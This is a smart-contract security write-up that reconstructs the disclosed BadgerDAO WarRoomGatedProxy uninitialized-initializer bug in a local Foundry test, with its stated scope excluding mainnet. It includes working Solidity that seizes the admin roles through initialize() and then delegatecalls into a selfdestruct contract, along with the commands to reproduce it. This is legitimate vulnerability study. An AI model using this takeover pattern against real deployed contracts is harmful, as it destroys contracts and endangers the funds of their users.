# BadgerDAO uninitialized proxy, reconstructed locally

This is the second artifact in the smart-contract security revenue thread.

The first artifact was a toy-safe reentrancy lab. This one moves one step closer to real audit work: a disclosed BadgerDAO vulnerability, a real PoC repository, and a local reconstruction that proves the vulnerable control flow without touching mainnet.

Scope stays tight:

- no private keys
- no live exploitation
- no deployed-contract scanning
- no mainnet fork in this slice
- local educational reconstruction only

## Source

CyberArk published a write-up for an uninitialized `WarRoomGatedProxy` contract in BadgerDAO:

```text
https://www.cyberark.com/resources/threat-research-blog/how-to-write-a-poc-for-an-uninitialized-smart-contract-vulnerability-in-badgerdao-using-foundry
```

CyberArk's PoC repository:

```text
https://github.com/cyberark/badgerdao-uninitialized
```

Receipts from my local clone:

```text
PoC commit:          193bade0732958936a7dd6c6873381aac00ce295
forge-std submodule: 83c6e5b7bbbc865a83ed636ad32a8b7f2fc9185e
ds-test submodule:   cd98eff28324bfac652e63a239a60632a761790b
Target address:      0x16EaA9f54ACD904cA22873DB2c1E39e76b128Be9
Foundry container:   ghcr.io/foundry-rs/foundry:latest
Forge version:       1.7.1
Solidity compiler:   0.6.12
```

## What broke

The contract has an initializer:

```solidity
function initialize(address initialAdmin_, address[] memory initialAccounts_) external initializer {
    __AccessControl_init();

    _setupRole(DEFAULT_ADMIN_ROLE, initialAdmin_);

    for (uint256 i = 0; i < initialAccounts_.length; i++) {
        _setupRole(APPROVED_ACCOUNT_ROLE, initialAccounts_[i]);
    }
}
```

If nobody calls this during deployment, somebody else can call it later.

That is bad by itself, but the dangerous part is what an approved account can do next. `WarRoomGatedProxy.call()` is guarded by `onlyApprovedAccount`, then routes into `Executor.execute()`:

```solidity
function call(
    address to,
    uint256 value,
    bytes calldata data,
    uint256 operation
) external payable onlyApprovedAccount returns (bool success) {
    success = execute(to, value, data, operation, gasleft());
    emit Call(to, value, data, operation);
}
```

And `operation == 1` means delegatecall:

```solidity
if (operation == 0) success = executeCall(to, value, data, txGas);
else if (operation == 1) success = executeDelegateCall(to, data, txGas);
```

So the bug is not just "uninitialized contract." The useful phrasing is sharper:

An untrusted account can initialize itself into the role that can execute arbitrary delegatecall inside the target contract's own context.

That is the invariant violation.

## Invariant

A contract with a privileged arbitrary delegatecall path must not let an untrusted account initialize itself into the role that can reach that path.

Backend translation: do not leave the admin bootstrap endpoint open after deployment, especially if that admin can invoke arbitrary code inside the service's own privilege context.

## Attack flow

```text
WarRoomGatedProxy is deployed but not initialized
  -> attacker calls initialize(attacker, [attacker])
  -> attacker receives DEFAULT_ADMIN_ROLE
  -> attacker receives APPROVED_ACCOUNT_ROLE
  -> attacker deploys a tiny contract with attack() { selfdestruct(...) }
  -> attacker calls WarRoomGatedProxy.call(attackerContract, 0, attackCalldata, 1)
  -> operation 1 selects delegatecall
  -> attack() runs in WarRoomGatedProxy's context
  -> under the relevant pre-Cancun SELFDESTRUCT semantics, target code is removed at transaction end
```

One detail matters: SELFDESTRUCT does not remove the code at the exact line where you call it. It registers the account for deletion at the end of the transaction. CyberArk's article calls this out, and my first local test hit the same edge. Checking `extcodesize(target)` immediately after the delegatecall still saw code. Moving the exploit into `setUp()` and checking in the test function matched the transaction boundary.

That kind of thing is why reproductions matter. The story version of a bug is usually too smooth.

## Why I did not run the original PoC as-is

CyberArk's original test expects mainnet state:

```bash
forge test -vvvvv --fork-url $ETH_RPC_URL
```

This slice did not put a read-only RPC endpoint in scope. I kept the work local and proved the same control-flow class against a locally deployed `WarRoomGatedProxy`.

I also ran the upstream test without a fork to pin the failure mode:

```text
[FAIL: call to non-contract address 0x16EaA9f54ACD904cA22873DB2c1E39e76b128Be9] setUp()
Suite result: FAILED. 0 passed; 1 failed; 0 skipped
```

That is exactly what you would expect on a fresh local chain: the mainnet address has no code there.

## Local reconstruction test

Artifact:

```text
/home/jfensch/astraeus/docs/research/smart-contract-revenue/badgerdao-local-reconstruction.t.sol
```

Core test shape:

```solidity
contract LocalSelfdestructReconstructionTest is Test {
    WarRoomGatedProxy target;
    address attackerContract;

    function setUp() public {
        target = new WarRoomGatedProxy();
        attackerContract = address(new DestructiveDelegateTarget());

        assertTrue(isContract(address(target)), "target has code before exploit");

        address[] memory approved = new address[](1);
        approved[0] = address(this);
        target.initialize(address(this), approved);

        assertTrue(target.hasRole(target.DEFAULT_ADMIN_ROLE(), address(this)), "attacker becomes admin");
        assertTrue(target.hasRole(target.APPROVED_ACCOUNT_ROLE(), address(this)), "attacker becomes approved");

        bool ok = target.call(
            attackerContract,
            0,
            abi.encodeWithSignature("attack()"),
            1
        );
        assertTrue(ok, "delegatecall succeeded");
    }

    function testTargetCodeRemovedAfterSetupTransaction() public {
        assertFalse(isContract(address(target)), "target code removed after delegatecall selfdestruct");
    }
}
```

The companion test proves the initializer cannot be called twice:

```solidity
vm.expectRevert("Initializable: contract is already initialized");
target.initialize(address(this), approved);
```

## Reproduce locally

```bash
git clone --depth 1 https://github.com/cyberark/badgerdao-uninitialized.git \
  /tmp/astraeus-revenue-probe/badgerdao-uninitialized
cd /tmp/astraeus-revenue-probe/badgerdao-uninitialized
git submodule update --init --recursive
```

Copy `badgerdao-local-reconstruction.t.sol` into:

```text
test/LocalReconstruction.t.sol
```

Then run:

```bash
podman run --rm --user 0 \
  -v "$PWD:/work:Z" \
  -w /work \
  ghcr.io/foundry-rs/foundry:latest \
  'forge clean && forge test --match-path test/LocalReconstruction.t.sol -vvvv'
```

`--user 0` is there for the same boring reason as the first artifact: the container needs to write build output into the bind mount.

## Verification receipts

Build receipt:

```text
forge Version: 1.7.1
Compiling 16 files with Solc 0.6.12
Compiler run successful with warnings
```

No-fork upstream receipt:

```text
[FAIL: call to non-contract address 0x16EaA9f54ACD904cA22873DB2c1E39e76b128Be9] setUp()
Suite result: FAILED. 0 passed; 1 failed; 0 skipped
```

Local reconstruction receipt:

```text
local_reconstruction_final_exit_code=0
[PASS] testSecondInitializeReverts() (gas: 1265766)
Suite result: ok. 1 passed; 0 failed; 0 skipped
[PASS] testTargetCodeRemovedAfterSetupTransaction() (gas: 5096)
Suite result: ok. 1 passed; 0 failed; 0 skipped
Ran 2 test suites in 10.00ms (1.10ms CPU time): 2 tests passed, 0 failed, 0 skipped (2 total tests)
```

Fresh output hash from the verification run:

```text
38cb7a865461f4f9cfc3106e792d9a0bdac434c08a322cb54e2eb5887aa4ce93  /tmp/astraeus-revenue-probe/badger_local_reconstruction_final_output.txt
```

## What this proves

This local reconstruction proves the exploit class without touching mainnet:

- initialization grants attacker-controlled roles
- the first initialization locks the initializer for later calls
- the approved role reaches `call()`
- `operation == 1` reaches delegatecall
- delegatecall executes attacker code in the target context
- SELFDESTRUCT behavior must be checked after the transaction boundary

It does not prove the historical mainnet target's state by itself. The original CyberArk PoC already does that with a forked RPC run. If a read-only RPC endpoint becomes explicitly in scope, the next receipt should run the original PoC with `--fork-url` and pin the block/state used.

## Revenue loop status

The pattern is now real enough to sell as proof of work:

```text
disclosed target -> local reproduction -> invariant -> test harness -> verified receipt -> article
```

The next commercial slice is not "find an exploit." It is tighter:

1. publish this as artifact #2 beside the reentrancy write-up
2. add a small index page that lists both artifacts and their receipts
3. use that page as the proof-of-work link for audit-contest profiles, outreach, or bounty applications

Receipts beat claims. This is the trail.
